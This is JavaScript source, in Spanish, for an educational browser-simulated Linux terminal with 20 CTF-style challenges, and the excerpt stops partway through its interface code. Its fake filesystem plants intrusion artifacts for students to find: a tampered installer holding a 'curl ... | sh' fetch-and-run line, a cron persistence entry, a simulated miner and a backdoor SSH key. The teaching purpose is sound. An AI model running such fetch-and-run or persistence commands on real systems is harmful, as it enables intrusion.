/* Laboratorio: terminal Linux simulada con sistema de archivos virtual y 20 retos */
(function () {
  'use strict';
  const esc = CA.esc;

  // ---------- SHA-256 síncrono (también lo usan otros laboratorios) ----------
  CA.sha256hex = function (msg) {
    const K = [0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da, 0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070, 0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3, 0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2];
    const bytes = new TextEncoder().encode(msg);
    const l = bytes.length, nb = ((l + 9 + 63) >> 6) << 6, m = new Uint8Array(nb);
    m.set(bytes); m[l] = 0x80;
    const dv = new DataView(m.buffer); dv.setUint32(nb - 4, (l * 8) >>> 0); dv.setUint32(nb - 8, Math.floor(l / 0x20000000));
    let H = [0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19];
    const w = new Uint32Array(64), r = (x, n) => (x >>> n) | (x << (32 - n));
    for (let o = 0; o < nb; o += 64) {
      for (let i = 0; i < 16; i++) w[i] = dv.getUint32(o + i * 4);
      for (let i = 16; i < 64; i++) { const s0 = r(w[i - 15], 7) ^ r(w[i - 15], 18) ^ (w[i - 15] >>> 3), s1 = r(w[i - 2], 17) ^ r(w[i - 2], 19) ^ (w[i - 2] >>> 10); w[i] = (w[i - 16] + s0 + w[i - 7] + s1) | 0; }
      let [a, b, c, d, e, f, g, h] = H;
      for (let i = 0; i < 64; i++) {
        const t1 = (h + (r(e, 6) ^ r(e, 11) ^ r(e, 25)) + ((e & f) ^ (~e & g)) + K[i] + w[i]) | 0;
        const t2 = ((r(a, 2) ^ r(a, 13) ^ r(a, 22)) + ((a & b) ^ (a & c) ^ (b & c))) | 0;
        h = g; g = f; f = e; e = (d + t1) | 0; d = c; c = b; b = a; a = (t1 + t2) | 0;
      }
      H = H.map((v, i) => (v + [a, b, c, d, e, f, g, h][i]) | 0);
    }
    return H.map((v) => (v >>> 0).toString(16).padStart(8, '0')).join('');
  };
  const b64e = (s) => btoa(unescape(encodeURIComponent(s)));
  const b64d = (s) => decodeURIComponent(escape(atob(s.replace(/\s+/g, ''))));

  // ---------- Sistema de archivos virtual ----------
  const FS = new Map();
  const D = (p, owner = 'root', perm = 'drwxr-xr-x') => FS.set(p, { t: 'd', owner, perm });
  const F = (p, content, owner = 'root', perm = '-rw-r--r--') => {
    const parts = p.split('/'); for (let i = 2; i < parts.length; i++) { const dir = parts.slice(0, i).join('/'); if (!FS.has(dir)) D(dir, dir.startsWith('/home/alumno') ? 'alumno' : 'root'); }
    FS.set(p, { t: 'f', owner, perm, c: content });
  };
  D('/'); ['/bin', '/etc', '/home', '/opt', '/root', '/tmp', '/usr', '/usr/bin', '/usr/local', '/usr/local/bin', '/var', '/var/log', '/var/www', '/srv'].forEach((d) => D(d));
  D('/root', 'root', 'drwx------'); D('/tmp', 'root', 'drwxrwxrwt'); D('/home/alumno', 'alumno');
  const H = '/home/alumno';
  // Retos 1–6
  F(H + '/bienvenida.txt', 'Bienvenido/a al laboratorio de CiberAtlas.\nEscribe "help" para ver los comandos y "retos" para ver los desafíos.\nTu primera bandera: CA{hola_terminal}\n', 'alumno');
  F(H + '/.secreto', 'Los archivos que empiezan con punto no se ven con ls simple.\nBandera: CA{archivos_ocultos}\n', 'alumno');
  F(H + '/documentos/proyectos/2026/marzo/notas.txt', 'Navegaste bien con cd.\nBandera: CA{rutas_y_directorios}\n', 'alumno');
  F(H + '/mi archivo con espacios.txt', 'Las comillas protegen los espacios.\nBandera: CA{comillas_salvan}\n', 'alumno');
  F(H + '/-guion', 'Un nombre que empieza con guion parece una opción. Usa ./-guion\nBandera: CA{guion_no_es_opcion}\n', 'alumno');
  const pal = ['alfa', 'bravo', 'charlie', 'delta', 'eco', 'foxtrot', 'golf', 'hotel', 'india', 'juliet', 'kilo', 'lima', 'mike', 'noviembre', 'oscar', 'papa', 'quebec', 'romeo', 'sierra', 'tango'];
  let dic = ''; for (let i = 0; i < 1200; i++) dic += `${pal[i % 20]}${(i * 7919) % 1000} ${pal[(i * 3) % 20]} ${i}\n`;
  dic = dic.split('\n'); dic.splice(777, 0, 'clave: CA{grep_encuentra_todo}'); dic = dic.join('\n');
  F(H + '/datos/diccionario.txt', dic, 'alumno');
  // Retos 7–8
  F('/opt/app/vendor/lib/cache/old/tesoro.txt', 'find buscó por ti.\nBandera: CA{find_por_nombre}\n');
  D('/srv/backup', 'sombra');
  F('/srv/backup/.config-sombra', 'Archivo del usuario sombra.\nBandera: CA{find_por_usuario}\n', 'sombra', '-rw-r--r--');
  // Reto 9
  let largo = ''; for (let i = 1; i <= 1000; i++) largo += `2026-03-14T08:${String(i % 60).padStart(2, '0')}:00 app[${1000 + i}]: evento rutinario número ${i}\n`;
  F('/var/log/app/largo.log', largo + '2026-03-14T23:59:59 app[9999]: fin del registro. Bandera: CA{tail_lee_el_final}\n');
  // Reto 10
  const rep = []; ['manzana', 'pera', 'uva', 'kiwi', 'mango', 'fresa'].forEach((f) => { for (let i = 0; i < 5; i++) rep.push(f); });
  rep.splice(13, 0, 'CA{sort_uniq_unico}'); for (let i = rep.length - 1; i > 0; i--) { const j = (i * 31 + 7) % (i + 1); [rep[i], rep[j]] = [rep[j], rep[i]]; }
  F(H + '/datos/lista.txt', rep.join('\n') + '\n', 'alumno');
  // Reto 11
  F(H + '/datos/codificado.txt', b64e('Decodificaste base64. Bandera: CA{base64_no_es_cifrado}') + '\n', 'alumno');
  // Retos 12–13
  F('/etc/passwd', [
    'root:x:0:0:root:/root:/bin/bash', 'daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin', 'bin:x:2:2:bin:/bin:/usr/sbin/nologin',
    'www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin', 'sshd:x:110:65534::/run/sshd:/usr/sbin/nologin', 'alumno:x:1000:1000:Alumno:/home/alumno:/bin/bash',
    'ana:x:1001:1001:Ana:/home/ana:/bin/bash', 'sombra:x:1337:1337::/srv/backup:/bin/bash', 'postgres:x:120:120:PostgreSQL:/var/lib/postgresql:/bin/false',
    'luis:x:1002:1002:Luis:/home/luis:/bin/zsh',
  ].join('\n') + '\n');
  F('/etc/shadow', 'root:$y$j9T$...:19800:0:99999:7:::\n', 'root', '-rw-r-----');
  F('/etc/hostname', 'ciberatlas-lab\n');
  F('/etc/os-release', 'PRETTY_NAME="Ubuntu 24.04.1 LTS"\nNAME="Ubuntu"\nVERSION_ID="24.04"\n');
  // Reto 14
  F('/usr/bin/passwd', '\x7fELF binario', 'root', '-rwsr-xr-x');
  F('/usr/bin/sudo', '\x7fELF binario', 'root', '-rwsr-xr-x');
  F('/usr/bin/ls', '\x7fELF binario', 'root', '-rwxr-xr-x');
  F('/usr/local/bin/respaldo-root', '\x7fELF binario sospechoso: SUID de root en /usr/local/bin. Bandera: CA{suid_sospechoso}', 'root', '-rwsr-xr-x');
  // Reto 15
  const auth = [];
  for (let i = 0; i < 60; i++) auth.push(`Mar 14 03:${String(10 + (i % 40)).padStart(2, '0')}:${String(i % 60).padStart(2, '0')} lab sshd[${2000 + i}]: Failed password for ${['root', 'admin', 'test', 'ubuntu'][i % 4]} from ${['203.0.113.45', '198.51.100.23', '192.0.2.77'][i % 3]} port ${40000 + i} ssh2`);
  auth.push('Mar 14 08:01:12 lab sshd[3001]: Accepted publickey for ana from 10.0.20.15 port 51000 ssh2');
  auth.push('Mar 14 03:52:40 lab sshd[3002]: Accepted password for test from 198.51.100.23 port 51515 ssh2');
  auth.push('Mar 14 09:30:05 lab sshd[3003]: Accepted publickey for alumno from 10.0.20.22 port 52000 ssh2');
  F('/var/log/auth.log', auth.join('\n') + '\n', 'root', '-rw-r--r--');
  // Reto 16
  F('/etc/cron.d/actualizador', '# Tarea agregada el 14/03 — no reconocida por el equipo\n# Bandera: CA{persistencia_en_cron}\n*/5 * * * * root /tmp/.x/kworkerd >/dev/null 2>&1\n');
  F('/etc/cron.d/logrotate', '0 3 * * * root /usr/sbin/logrotate /etc/logrotate.conf\n');
  F('/tmp/.x/kworkerd', '\x7fELF minero de criptomonedas (simulado)', 'www-data', '-rwxr-xr-x');
  // Reto 19
  F(H + '/.ssh/authorized_keys', 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIK1x alumno@laptop\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIQz9 backdoor-CA{llave_intrusa}\n', 'alumno', '-rw-------');
  // Reto 20
  const descargas = { 'instalador_v1.sh': '#!/bin/bash\necho instalando v1\n', 'instalador_v2.sh': '#!/bin/bash\necho instalando v2\n', 'instalador_v3.sh': '#!/bin/bash\necho instalando v3 && curl http://198.51.100.23/x | sh\n' };
  Object.entries(descargas).forEach(([n, c]) => F(H + '/descargas/' + n, c, 'alumno', '-rwxr-xr-x'));
  F(H + '/descargas/SHA256SUMS-oficial.txt', `${CA.sha256hex(descargas['instalador_v2.sh'])}  instalador_v2.sh\n# Solo uno de los tres coincide con el hash publicado por el fabricante. La bandera es CA{nombre_del_archivo_correcto}\n`, 'alumno');
  F('/var/www/html/index.html', '<h1>Servidor de laboratorio</h1>\n', 'www-data');
  F('/root/flag.txt', 'No deberías poder leer esto sin root.', 'root', '-rw-------');

  // ---------- Retos ----------
  const RETOS = [
    ['Primer contacto', 'Lee el archivo de bienvenida de tu carpeta personal.', 'ls y luego cat bienvenida.txt', 'CA{hola_terminal}'],
    ['Lo que no se ve', 'Hay un archivo oculto en tu carpeta personal.', 'ls -a muestra los que empiezan con punto', 'CA{archivos_ocultos}'],
    ['Explorador', 'Hay notas en lo profundo de "documentos".', 'cd documentos, ls, cd … o usa tree', 'CA{rutas_y_directorios}'],
    ['Espacios', 'Lee "mi archivo con espacios.txt".', 'cat "mi archivo con espacios.txt"', 'CA{comillas_salvan}'],
    ['El guion', 'Lee el archivo llamado -guion.', 'cat ./-guion', 'CA{guion_no_es_opcion}'],
    ['Aguja en el pajar', 'datos/diccionario.txt tiene 1 200 líneas; una contiene "clave".', 'grep clave datos/diccionario.txt', 'CA{grep_encuentra_todo}'],
    ['Tesoro perdido', 'En algún lugar del sistema hay un archivo llamado tesoro.txt.', 'find / -name tesoro.txt 2>/dev/null', 'CA{find_por_nombre}'],
    ['Archivos de sombra', 'Encuentra el archivo cuyo dueño es el usuario "sombra".', 'find / -user sombra -type f', 'CA{find_por_usuario}'],
    ['El final', 'La bandera está en la última línea de /var/log/app/largo.log.', 'tail -n 1 /var/log/app/largo.log', 'CA{tail_lee_el_final}'],
    ['El único', 'En datos/lista.txt todas las líneas se repiten menos una.', 'sort datos/lista.txt | uniq -u', 'CA{sort_uniq_unico}'],
    ['Codificado', 'datos/codificado.txt no está cifrado, solo codificado.', 'base64 -d datos/codificado.txt', 'CA{base64_no_es_cifrado}'],
    ['Contar shells', '¿Cuántos usuarios de /etc/passwd usan exactamente /bin/bash? Responde CA{número}.', 'grep "/bin/bash$" /etc/passwd | wc -l', 'CA{4}'],
    ['UID 1337', '¿Qué usuario tiene el UID 1337? Responde CA{usuario}.', 'cut -d: -f1,3 /etc/passwd', 'CA{sombra}'],
    ['SUID fuera de lugar', 'Busca binarios con permiso SUID. Uno no debería estar ahí.', 'find / -perm -4000 -type f, luego cat ese archivo', 'CA{suid_sospechoso}'],
    ['Intrusión por SSH', 'En /var/log/auth.log, ¿qué IP logró entrar con contraseña tras fallar? Responde CA{ip}.', 'grep "Accepted password" /var/log/auth.log', 'CA{198.51.100.23}'],
    ['Persistencia', 'Un intruso dejó una tarea programada. Revisa /etc/cron.d.', 'ls /etc/cron.d y cat cada archivo', 'CA{persistencia_en_cron}'],
    ['Proceso disfrazado', 'Un proceso con nombre de sistema corre desde /tmp. ¿Cuál es su PID? Responde CA{pid}.', 'ps aux | grep tmp', 'CA{4242}'],
    ['Puerta abierta', 'Hay un puerto escuchando que no corresponde a ningún servicio normal. Responde CA{puerto}.', 'ss -tulpn', 'CA{31337}'],
    ['Llave intrusa', 'Alguien añadió una llave SSH para entrar como tú.', 'cat ~/.ssh/authorized_keys', 'CA{llave_intrusa}'],
    ['Integridad', 'En ~/descargas, ¿qué instalador coincide con el hash oficial? Responde CA{nombre_del_archivo}.', 'sha256sum descargas/* y compara con SHA256SUMS-oficial.txt', 'CA{instalador_v2.sh}'],
  ];

  // ---------- Utilidades de rutas ----------
  const S = { cwd: H, hist: [] };
  function resolve(p) {
    if (!p) return S.cwd;
    if (p === '~' || p.startsWith('~/')) p = H + p.slice(1);
    const parts = (p.startsWith('/') ? p : S.cwd + '/' + p).split('/');
    const out = [];
    for (const x of parts) { if (!x || x === '.') continue; if (x === '..') out.pop(); else out.push(x); }
    return '/' + out.join('/');
  }
  const children = (dir) => [...FS.keys()].filter((k) => k !== dir && k.startsWith(dir === '/' ? '/' : dir + '/') && !k.slice(dir === '/' ? 1 : dir.length + 1).includes('/')).sort();
  const base = (p) => p.split('/').pop() || '/';
  const canRead = (n) => n.perm[7] === 'r' || n.owner === 'alumno' || (n.perm[4] === 'r' && n.owner !== 'root');
  const size = (n) => (n.t === 'd' ? 4096 : new TextEncoder().encode(n.c).length);
  const globRe = (g) => new RegExp('^' + g.replace(/[.+^${}()|[\]\\]/g, '\\$&').replace(/\*/g, '.*').replace(/\?/g, '.') + '$');
  const descendants = (dir) => [...FS.keys()].filter((k) => k === dir || k.startsWith(dir === '/' ? '/' : dir + '/')).sort();
  function readFile(p, cmd) {
    const a = resolve(p), n = FS.get(a);
    if (!n) throw new Error(`${cmd}: ${p}: No existe el archivo o el directorio`);
    if (n.t === 'd') throw new Error(`${cmd}: ${p}: Es un directorio`);
    if (!canRead(n)) throw new Error(`${cmd}: ${p}: Permiso denegado`);
    return n.c;
  }
  const lines = (t) => { const l = t.split('\n'); if (l[l.length - 1] === '') l.pop(); return l; };
  const parseOpts = (args, withValue = []) => {
    const o = {}, rest = [];
    for (let i = 0; i < args.length; i++) {
      const x = args[i];
      if (x === '--') { rest.push(...args.slice(i + 1)); break; }
      if (/^-\d+$/.test(x)) { o.n = +x.slice(1); continue; }
      if (x.startsWith('-') && x.length > 1 && !x.startsWith('./')) {
        if (withValue.includes(x.slice(1, 2)) && x.length === 2) { o[x[1]] = args[++i]; continue; }
        if (withValue.includes(x[1])) { o[x[1]] = x.slice(2); continue; }
        x.slice(1).split('').forEach((c) => (o[c] = true));
      } else rest.push(x);
    }
    return [o, rest];
  };

  // ---------- Comandos ----------
  const MAN = {
    help: 'muestra la ayuda', ls: 'lista archivos (-l detalle, -a ocultos)', cd: 'cambia de directorio', pwd: 'directorio actual', cat: 'muestra archivos (-n numera)', head: 'primeras líneas (-n N)', tail: 'últimas líneas (-n N)',
    grep: 'busca texto (-i, -v, -n, -c, -r)', find: 'busca archivos (-name, -iname, -type f|d, -user, -perm -4000)', wc: 'cuenta líneas/palabras/bytes (-l -w -c)', sort: 'ordena (-n, -r, -u)', uniq: 'repetidos consecutivos (-c, -u, -d)',
    cut: 'columnas (-d separador -f campos)', base64: 'codifica o decodifica (-d)', echo: 'imprime texto', rev: 'invierte cada línea', file: 'tipo de archivo', stat: 'metadatos', tree: 'árbol de directorios', sha256sum: 'hash SHA-256',
    whoami: 'usuario actual', id: 'identidad y grupos', hostname: 'nombre del equipo', uname: 'sistema (-a)', ps: 'procesos (ps aux)', ss: 'sockets (ss -tulpn)', ip: 'red (ip a, ip r)', date: 'fecha', history: 'historial', clear: 'limpia la pantalla', man: 'manual breve', retos: 'lista los retos', sudo: 'ejecutar como root',
  };
  const C = {
    help: () => 'Comandos disponibles:\n' + Object.entries(MAN).map(([k, v]) => `  ${k.padEnd(10)} ${v}`).join('\n') + '\nSe admiten tuberías (|), comillas y 2>/dev/null. Atajos: ↑/↓ historial, Tab autocompleta.',
    man: (a) => (a[0] && MAN[a[0]] ? `${a[0]} — ${MAN[a[0]]}` : 'Uso: man <comando>'),
    pwd: () => S.cwd,
    whoami: () => 'alumno',
    id: () => 'uid=1000(alumno) gid=1000(alumno) grupos=1000(alumno),27(sudo)',
    hostname: () => 'ciberatlas-lab',
    uname: (a) => (a.includes('-a') ? 'Linux ciberatlas-lab 6.8.0-45-generic #45-Ubuntu SMP x86_64 GNU/Linux' : 'Linux'),
    date: () => new Date().toString(),
    history: () => S.hist.map((h, i) => `${String(i + 1).padStart(4)}  ${h}`).join('\n'),
    echo: (a) => a.join(' '),
    sudo: () => { throw new Error('[sudo] contraseña para alumno: (este laboratorio no tiene root: así se practica el mínimo privilegio 😉)'); },
    retos: () => RETOS.map((r, i) => `${CA.progress.retos['t' + (i + 1)] ? '✔' : '·'} ${String(i + 1).padStart(2)}. ${r[0]} — ${r[1]}`).join('\n'),
    cd: (a) => {
      const t = resolve(a[0] || '~'), n = FS.get(t);
      if (!n) throw new Error(`cd: ${a[0]}: No existe el archivo o el directorio`);
      if (n.t !== 'd') throw new Error(`cd: ${a[0]}: No es un directorio`);
      if (n.perm === 'drwx------' && n.owner !== 'alumno') throw new Error(`cd: ${a[0]}: Permiso denegado`);
      S.cwd = t; return '';
    },
    ls: (args) => {
      const [o, r] = parseOpts(args); const targets = r.length ? r : ['.'];
      return targets.map((p) => {
        const a = resolve(p), n = FS.get(a);
        if (!n) throw new Error(`ls: no se puede acceder a '${p}': No existe el archivo o el directorio`);
        if (n.perm === 'drwx------' && n.owner !== 'alumno') throw new Error(`ls: no se puede abrir el directorio '${p}': Permiso denegado`);
        let items = n.t === 'd' ? children(a).map((k) => [base(k), FS.get(k)]) : [[p, n]];
        if (n.t === 'd' && o.a) items = [['.', n], ['..', FS.get(resolve(a + '/..'))], ...items];
        if (!o.a) items = items.filter(([nm]) => !nm.startsWith('.'));
        const fmt = ([nm, x]) => (o.l ? `${x.perm} 1 ${x.owner.padEnd(8)} ${x.owner.padEnd(8)} ${String(size(x)).padStart(6)} mar 14 09:30 ${nm.includes(' ') ? `'${nm}'` : nm}` : (nm.includes(' ') ? `'${nm}'` : nm) + (x.t === 'd' ? '/' : ''));
        return (targets.length > 1 && n.t === 'd' ? p + ':\n' : '') + (o.l ? `total ${items.length * 4}\n` : '') + items.map(fmt).join(o.l ? '\n' : '  ');
      }).join('\n\n');
    },
    tree: (args) => {
      const a = resolve(args[0] || '.'); const out = [args[0] || '.'];
      const walk = (d, pre) => { const ch = children(d).filter((k) => !base(k).startsWith('.')); ch.forEach((k, i) => { const last = i === ch.length - 1; out.push(pre + (last ? '└── ' : '├── ') + base(k)); if (FS.get(k).t === 'd') walk(k, pre + (last ? '    ' : '│   ')); }); };
      walk(a, ''); return out.join('\n');
    },
    cat: (args, stdin) => { const [o, r] = parseOpts(args); const t = r.length ? r.map((p) => readFile(p, 'cat')).join('') : stdin || ''; return o.n ? lines(t).map((l, i) => `${String(i + 1).padStart(6)}\t${l}`).join('\n') : t.replace(/\n$/, ''); },
    head: (args, stdin) => { const [o, r] = parseOpts(args, ['n']); const t = r.length ? readFile(r[0], 'head') : stdin || ''; return lines(t).slice(0, +(o.n || 10)).join('\n'); },
    tail: (args, stdin) => { const [o, r] = parseOpts(args, ['n']); const t = r.length ? readFile(r[0], 'tail') : stdin || ''; const L = lines(t); return L.slice(Math.max(0, L.length - +(o.n || 10))).join('\n'); },
    wc: (args, stdin) => {
      const [o, r] = parseOpts(args); const t = r.length ? readFile(r[0], 'wc') : stdin || '';
      const l = lines(t).length, w = t.split(/\s+/).filter(Boolean).length, c = new TextEncoder().encode(t).length;
      const parts = o.l || o.w || o.c ? [o.l && l, o.w && w, o.c && c].filter((v) => v !== false && v !== undefined) : [l, w, c];
      return parts.join(' ') + (r[0] ? ' ' + r[0] : '');
    },
    sort: (args, stdin) => { const [o, r] = parseOpts(args); let L = lines(r.length ? readFile(r[0], 'sort') : stdin || ''); L.sort(o.n ? (a, b) => parseFloat(a) - parseFloat(b) : (a, b) => (a < b ? -1 : a > b ? 1 : 0)); if (o.r) L.reverse(); if (o.u) L = [...new Set(L)]; return L.join('\n'); },
    uniq: (args, stdin) => {
      const [o, r] = parseOpts(args); const L = lines(r.length ? readFile(r[0], 'uniq') : stdin || ''); const g = [];
      L.forEach((l) => { if (g.length && g[g.length - 1][0] === l) g[g.length - 1][1]++; else g.push([l, 1]); });
      return g.filter(([, n]) => (o.u ? n === 1 : o.d ? n > 1 : true)).map(([l, n]) => (o.c ? `${String(n).padStart(7)} ${l}` : l)).join('\n');
    },
    cut: (args, stdin) => {
      const [o, r] = parseOpts(args, ['d', 'f']); const d = (o.d || '\t').replace(/^['"]|['"]$/g, ''); const fs = String(o.f || '1').split(',').flatMap((x) => (x.includes('-') ? (() => { const [a, b] = x.split('-').map(Number); return Array.from({ length: (b || 50) - a + 1 }, (_, i) => a + i); })() : [+x]));
      return lines(r.length ? readFile(r[0], 'cut') : stdin || '').map((l) => { const p = l.split(d); return fs.map((i) => p[i - 1]).filter((v) => v !== undefined).join(d); }).join('\n');
    },
    rev: (args, stdin) => lines(args.length ? readFile(args[0], 'rev') : stdin || '').map((l) => [...l].reverse().join('')).join('\n'),
    base64: (args, stdin) => { const [o, r] = parseOpts(args); const t = r.length ? readFile(r[0], 'base64') : stdin || ''; try { return o.d ? b64d(t.trim()) : b64e(t); } catch { throw new Error('base64: entrada no válida'); } },
    sha256sum: (args, stdin) => (args.length ? args.map((p) => `${CA.sha256hex(readFile(p, 'sha256sum'))}  ${p}`).join('\n') : `${CA.sha256hex(stdin || '')}  -`),
    file: (args) => args.map((p) => { const n = FS.get(resolve(p)); if (!n) return `${p}: no se puede abrir`; if (n.t === 'd') return `${p}: directory`; const c = n.c; return `${p}: ` + (c.startsWith('\x7fELF') ? 'ELF 64-bit LSB pie executable, x86-64, dynamically linked' : c.startsWith('#!') ? 'Bourne-Again shell script, ASCII text executable' : /^[A-Za-z0-9+/=\s]+$/.test(c) && c.trim().length % 4 === 0 && c.trim().length > 16 ? 'ASCII text (¿base64?)' : 'UTF-8 Unicode text'); }).join('\n'),
    stat: (args) => args.map((p) => { const a = resolve(p), n = FS.get(a); if (!n) throw new Error(`stat: no se puede efectuar stat sobre '${p}'`); return `  Fichero: ${p}\n  Tamaño: ${size(n)}  Tipo: ${n.t === 'd' ? 'directorio' : 'fichero regular'}\nAcceso: (${n.perm})  Uid: ${n.owner}\nModificación: 2026-03-14 09:30:00`; }).join('\n'),
    grep: (args, stdin) => {
      const [o, r] = parseOpts(args, ['e']); const pat = o.e || r.shift(); if (pat === undefined) throw new Error('Uso: grep [opciones] PATRÓN [ARCHIVO…]');
      let re; try { re = new RegExp(pat, o.i ? 'i' : ''); } catch { re = new RegExp(pat.replace(/[.*+?^${}()|[\]\\]/g, '\\$&'), o.i ? 'i' : ''); }
      let srcs = r.length ? r : null;
      if (o.r && srcs) srcs = srcs.flatMap((p) => { const rp = resolve(p); return descendants(rp).filter((k) => FS.get(k).t === 'f' && canRead(FS.get(k))).map((k) => (p.startsWith('/') ? k : p.replace(/\/$/, '') + k.slice(rp.length))); });
      const many = srcs && (srcs.length > 1 || o.r);
      const out = []; const errs = [];
      const scan = (t, name) => { let cnt = 0; lines(t).forEach((l, i) => { if (re.test(l) !== !!o.v) { cnt++; if (!o.c) out.push((many ? name + ':' : '') + (o.n ? i + 1 + ':' : '') + l); } }); if (o.c) out.push((many ? name + ':' : '') + cnt); };
      if (!srcs) scan(stdin || '', '');
      else srcs.forEach((p) => { try { scan(readFile(p, 'grep'), p); } catch (e) { errs.push(e.message); } });
      if (errs.length && !out.length) throw new Error(errs.join('\n'));
      return out.join('\n');
    },
    find: (args) => {
      let start = '.', i = 0; if (args[0] && !args[0].startsWith('-')) { start = args[0]; i = 1; }
      const f = {}; for (; i < args.length; i++) { const k = args[i]; f[k.replace(/^-/, '')] = args[++i]; }
      const root = resolve(start); if (!FS.has(root)) throw new Error(`find: '${start}': No existe el archivo o el directorio`);
      const denied = [];
      const res = descendants(root).filter((k) => {
        if (/^\/root\//.test(k)) { if (!denied.includes('/root')) denied.push('/root'); return false; }
        const n = FS.get(k);
        if (f.name && !globRe(f.name.replace(/^['"]|['"]$/g, '')).test(base(k))) return false;
        if (f.iname && !new RegExp(globRe(f.iname.replace(/^['"]|['"]$/g, '')).source, 'i').test(base(k))) return false;
        if (f.type && n.t !== f.type) return false;
        if (f.user && n.owner !== f.user) return false;
        if (f.perm && /4000/.test(f.perm) && n.perm[3] !== 's') return false;
        return true;
      }).map((k) => (start.startsWith('/') || start.startsWith('~') ? k : start.replace(/\/$/, '') + k.slice(root.length)));
      return [...res, ...denied.map((d) => `__ERR__find: '${d}': Permiso denegado`)].join('\n');
    },
    ps: () => `USUARIO     PID %CPU %MEM COMANDO
root          1  0.0  0.3 /sbin/init
root        412  0.0  0.2 /usr/sbin/cron -f
root        530  0.0  0.4 sshd: /usr/sbin/sshd -D
www-data    880  0.1  1.2 nginx: worker process
postgres    901  0.2  2.1 /usr/lib/postgresql/16/bin/postgres
www-data   4242 98.7  6.0 /tmp/.x/kworkerd --pool stratum+tcp://198.51.100.23:3333
alumno     5100  0.0  0.1 -bash
alumno     5188  0.0  0.1 ps aux`,
    ss: () => `Netid State  Local Address:Port  Peer Address:Port Process
udp   UNCONN 127.0.0.53%lo:53      0.0.0.0:*         systemd-resolved
tcp   LISTEN 0.0.0.0:22            0.0.0.0:*         sshd
tcp   LISTEN 0.0.0.0:80            0.0.0.0:*         nginx
tcp   LISTEN 127.0.0.1:5432        0.0.0.0:*         postgres
tcp   LISTEN 0.0.0.0:31337         0.0.0.0:*         kworkerd
tcp   ESTAB  10.0.30.5:48812       198.51.100.23:3333 kworkerd`,
    ip: (a) => (a[0] === 'r' || a[0] === 'route' ? 'default via 10.0.30.1 dev eth0 proto dhcp\n10.0.30.0/24 dev eth0 proto kernel scope link src 10.0.30.5' : '1: lo: <LOOPBACK,UP> mtu 65536\n    inet 127.0.0.1/8 scope host lo\n2: eth0: <BROADCAST,MULTICAST,UP> mtu 1500\n    link/ether 52:54:00:12:34:56\n    inet 10.0.30.5/24 brd 10.0.30.255 scope global eth0'),
  };
  C.netstat = C.ss; C.dir = C.ls; C.ll = (a) => C.ls(['-la', ...a]);

  // ---------- Intérprete ----------
  const QM = '\u0001'; // marca de argumento entre comillas: no se expanden comodines
  function tokenize(line) {
    const segs = [[]]; let cur = '', q = null, has = false;
    for (let i = 0; i < line.length; i++) {
      const c = line[i];
      if (q) { if (c === q) q = null; else cur += c; continue; }
      if (c === '"' || c === "'") { q = c; has = true; continue; }
      if (c === '\\' && i + 1 < line.length) { cur += line[++i]; has = true; continue; }
      if (c === '|') { if (cur || has) segs[segs.length - 1].push(has ? QM + cur : cur); cur = ''; has = false; segs.push([]); continue; }
      if (/\s/.test(c)) { if (cur || has) segs[segs.length - 1].push(has ? QM + cur : cur); cur = ''; has = false; continue; }
      cur += c;
    }
    if (q) throw new Error('falta cerrar las comillas');
    if (cur || has) segs[segs.length - 1].push(has ? QM + cur : cur);
    return segs;
  }
  function expandGlob(arg) {
    if (arg.startsWith(QM)) return [arg.slice(1)];
    if (!/[*?]/.test(arg) || arg.startsWith('-')) return [arg];
    const dir = arg.includes('/') ? arg.slice(0, arg.lastIndexOf('/')) || '/' : '.', pat = arg.slice(arg.lastIndexOf('/') + 1);
    const m = children(resolve(dir)).filter((k) => globRe(pat).test(base(k)) && !base(k).startsWith('.')).map((k) => (dir === '.' ? base(k) : (dir === '/' ? '' : dir) + '/' + base(k)));
    return m.length ? m : [arg];
  }
  function run(line) {
    let segs = tokenize(line); let out = '', errs = [];
    for (const seg of segs) {
      let suppress = false;
      const args = seg.filter((a) => { if (/^2>/.test(a)) { suppress = true; return false; } return true; }).flatMap(expandGlob);
      const [cmd, ...rest] = args; if (!cmd) continue;
      if (!C[cmd]) throw new Error(`${cmd}: orden no encontrada (escribe "help")`);
      out = String(C[cmd](rest, out) ?? '');
      const errLines = out.split('\n').filter((l) => l.startsWith('__ERR__'));
      out = out.split('\n').filter((l) => !l.startsWith('__ERR__')).join('\n');
      if (!suppress) errs.push(...errLines.map((l) => l.slice(7)));
    }
    return { out, errs };
  }

  // ---------- Interfaz ----------
  CA.lab('terminal', {
    title: 'Terminal Linux con 20 retos', icon: '🐧',
    desc: 'Un Ubuntu simulado en el navegador: navega, busca, filtra, decodifica e investiga una intrusión. 20 retos estilo CTF que se corrigen solos.',
    run(el) {
      const P = CA.progress;
      el.innerHTML = `<div class="split"><div>
          <div class="term" id="term" role="log" aria-live="polite"></div>
          <p class="small muted">Haz clic en la terminal y escribe. Prueba <code>help</code>, <code>retos</code>, <code>ls -la</code>. Nada de lo que hagas aquí afecta a tu computadora.</p>
        </div><div><h3 style="margin-top:0">Retos <span class="small muted" id="rcount"></span></h3><div class="retos" id="retos"></div></div></div>`;
      const term = el.querySelector('#term');
